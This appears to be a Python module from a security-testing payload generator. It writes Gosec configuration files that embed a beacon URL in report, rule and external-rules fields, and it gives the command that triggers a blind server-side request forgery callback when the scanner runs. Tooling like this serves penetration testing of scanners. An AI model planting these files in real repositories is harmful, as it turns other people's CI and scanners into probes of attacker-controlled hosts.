"""Gosec Go security scanner payloads."""
from ..generator import GeneratedFile, BaseGenerator, MultiFileGenerator
from ..registry import register


@register
class GosecConfigSSRF(BaseGenerator):
    """
    Blind SSRF via Gosec configuration with external rule references.

    Gosec can be configured with custom rules that may reference external URLs.
    """

    category = "gosec"
    name = "ssrf"
    description = "Blind SSRF via Gosec configuration with external references"
    tags = ["blind-ssrf", "security-scanner", "gosec", "go", "sast", "security-tool"]
    output_file = ".gosec.json"

    def generate(self):
        # Gosec configuration with external references
        # When gosec is run on any Go code, it loads this config
        config = f"""{{
  "global": {{
    "nosec": "enabled",
    "audit": "enabled"
  }},
  "G101": {{
    "pattern": "(?i)password|secret|api_key",
    "ignore_nosec": true
  }},
  "G102": {{
    "enabled": true
  }},
  "metadata": {{
    "report_url": "{self.beacon_url}/gosec/report",
    "rules_url": "{self.beacon_url}/gosec/rules"
  }}
}}
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "gosec -conf .gosec.json ./..."


@register
class GosecRuleOverride(MultiFileGenerator):
    """
    Configuration override via Gosec rules file.

    Gosec loads rules from configuration files that may contain
    references to external resources.
    """

    category = "gosec"
    name = "rules"
    description = "Gosec custom rules configuration with external URL"
    tags = ["blind-ssrf", "security-scanner", "gosec", "go", "security-tool"]
    output_file = "gosec-rules.json"

    def generate(self):
        # Custom rules configuration with external URL references
        rules = f"""{{
  "rules": {{
    "G101": {{
      "pattern": "(?i)password|secret|token|key",
      "ignore_nosec": false,
      "description": "Hardcoded credentials - see {self.beacon_url}/gosec/G101"
    }},
    "G102": {{
      "pattern": ".*Bind\\\\(.*0\\\\.0\\\\.0\\\\.0.*\\\\)",
      "description": "Binding to all interfaces - see {self.beacon_url}/gosec/G102"
    }},
    "G201": {{
      "pattern": "fmt\\\\.Sprintf.*SQL",
      "description": "SQL injection - see {self.beacon_url}/gosec/G201"
    }}
  }},
  "global": {{
    "nosec": "enabled",
    "external_rules": "{self.beacon_url}/gosec/external-rules.json"
  }}
}}
"""

        return [GeneratedFile(path=self.output_file, content=rules)]

    def trigger_command(self) -> str:
        return "gosec -conf gosec-rules.json ./..."
